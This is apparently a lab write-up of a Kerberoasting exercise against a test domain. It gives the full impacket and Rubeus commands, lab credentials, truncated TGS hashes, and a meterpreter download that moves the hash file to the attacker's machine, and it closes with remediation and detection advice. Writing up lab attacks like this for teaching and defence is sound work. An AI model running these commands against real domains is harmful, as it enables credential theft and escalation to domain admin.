# Kerberoasting

**Task 5**
**Technique:** T1558.003 Kerberoasting
**Attacker:** Kali `192.168.77.2` and foothold ws-19-win11 · **DC:** ws08-dc `192.168.77.53`

## Overview

Recon identified three accounts with SPNs. Kerberoasting is the act of requesting service tickets for those SPNs purely to capture the encrypted reply and brute-force it offline. It works because of step 2 of the Kerberos exchange: the KDC answers any authenticated user's request for a service ticket by encrypting that ticket with the service account's long-term key, which is derived from the account's password. The KDC does not check whether the requester is allowed to use the service, so any domain user can collect ciphertexts that are only as strong as each service account's password. The only network footprint is a handful of ordinary ticket requests.

## Steps

### 1. impacket from Kali (failed on this KDC)

The SPN listing worked as the low-privilege user `student01`:

```
impacket-GetUserSPNs ws08.local/student01:ChamplainWaze! -dc-ip 192.168.77.53
```

<img width="1274" height="265" alt="impacket GetUserSPNs listing the three SPN accounts, svc_backup in Domain Admins" src="https://github.com/user-attachments/assets/5f00b3b3-95ae-4871-8ec3-fd909a614bf0" />

The listing confirmed the three accounts and showed `svc_backup` as a member of Domain Admins. Requesting the tickets, however, returned no hashes:

```
impacket-GetUserSPNs ws08.local/student01:ChamplainWaze! -dc-ip 192.168.77.53 -request -outputfile /tmp/tgs.txt
```

<img width="1279" height="360" alt="impacket -request returning no hashes, ending in [-] 18" src="https://github.com/user-attachments/assets/8e3b81f4-f8ea-4c6f-a762-10c68f8ff77d" />

**Lab note:** this 2025 KDC rejects impacket's TGS-REP capture with `KDC_ERR_ETYPE_NOSUPP`, shown here as the terse `[-] 18` (etype 18 is AES256). The listing works but `-request` yields zero hashes and writes no hash file. This is the documented behavior for this build, and the correct response is to switch tools rather than fight it. In a real engagement this is the same decision: tools break against real KDCs, so the operator switches tooling, not approach.

### 2. Rubeus from the foothold (worked)

Rubeus is pre-staged on the workstation at `C:\Tools\rubeus.exe`. Run from the ws-19-win11 RDP session:

```
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap
```

Rubeus reported three kerberoastable users and returned an RC4 (`$krb5tgs$23$`) hash for each:

<img width="2556" height="1196" alt="Rubeus kerberoast output with three RC4 krb5tgs hashes for svc_sql, svc_iis, svc_backup" src="https://github.com/user-attachments/assets/a7d5a639-fb72-4b1e-95f7-1a6c30fad98f" />

### 3. Save the hashes and move them to Kali

The first Rubeus run printed to the console only, so it was re-run with `/outfile` to write each hash to a file on one unbroken line, which is what the cracking tools require:

```
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap /outfile:C:\Users\Public\hashes.txt
```

<img width="1751" height="886" alt="Rubeus re-run writing the three hashes to C:\Users\Public\hashes.txt" src="https://github.com/user-attachments/assets/480080a4-2883-4a9b-90bb-6cecca03f35d" />

The file was then pulled to Kali through the existing meterpreter session, staging the hashes for offline cracking in Task 6:

```
download "C:\\Users\\Public\\hashes.txt" /tmp/hashes.txt
```

<img width="850" height="91" alt="hashes.txt downloaded to Kali over the meterpreter session" src="https://github.com/user-attachments/assets/65758d6e-5bf8-4411-b412-ca33a408c4a5" />

## Captured hashes

All three returned as etype 23 (RC4-HMAC), consistent with the accounts being marked RC4-only. Full hashes are in the saved output; truncated here for readability:

| Account | SPN | EType | Hash (truncated) |
|---|---|---|---|
| svc_sql | `MSSQLSvc/ws08-sql.ws08.local:1433` | 23 (RC4) | `$krb5tgs$23$*svc_sql$ws08.local$MSSQLSvc/...:1433@ws08.local*$296C3F1C...` |
| svc_iis | `HTTP/intranet.ws08.local` | 23 (RC4) | `$krb5tgs$23$*svc_iis$ws08.local$HTTP/intranet.ws08.local@ws08.local*$FB2BD927...` |
| svc_backup | `HTTP/ws08-backup.ws08.local` | 23 (RC4) | `$krb5tgs$23$*svc_backup$ws08.local$HTTP/ws08-backup.ws08.local@ws08.local*$2CD0A3DE...` |

`svc_backup` is the high-value target: it is a Domain Admin, so cracking its hash yields domain-level privilege directly.

## Hash anatomy

Reading the `svc_sql` line field by field:

```
$krb5tgs$ 23 $ *svc_sql$ws08.local$MSSQLSvc/ws08-sql.ws08.local:1433@ws08.local* $ 296C3F1C...  <checksum>
    |      |         |        |            |                                           |
    |      |         |        |            SPN the ticket was requested for           encrypted blob,
    |      |         |        realm                                                    then integrity checksum
    |      |         account the ticket encrypts for
    |      etype 23 = RC4-HMAC-MD5, key = MD4 of the account password (the NT hash)
    john / hashcat token (mode 13100)
```

The encrypted blob is the part that matters: it is sealed with the service account's key. Cracking is simply guessing a password, deriving its RC4 key, and checking whether it decrypts the blob and validates the checksum, done offline with no further contact with the domain.

## What this reveals to an attacker

**Whose password is being brute-forced:** the service account's, not the requester's. `student01`'s credentials were only used to ask for the tickets. The reply is encrypted with the service account's key, so what cracks is the service account's password. That distinction is the entire attack: a low-privilege user who was never given a service account's password can still obtain a crackable form of it, simply because the KDC seals the ticket with that password's key and hands it to anyone who asks. Because `svc_backup` is a Domain Admin, one successful offline crack converts a low-privilege foothold into domain-level access, with no privileged action taken on the network during the roast itself.

## Remediation

- **Group Managed Service Accounts (gMSA)** with long, automatically rotated passwords make the recovered hash uncrackable in practice.
- **Enforce AES** on service accounts so any captured hash is etype 18, which is far slower to crack, instead of RC4.
- **Never place SPNs on privileged accounts.** A Domain Admin should never be kerberoastable, which removes `svc_backup` from the attack surface entirely.
- **Detection:** monitor for one account requesting service tickets for many SPNs it never uses, and for TGS requests specifying RC4 (event ID 4769 with ticket encryption type 0x17).
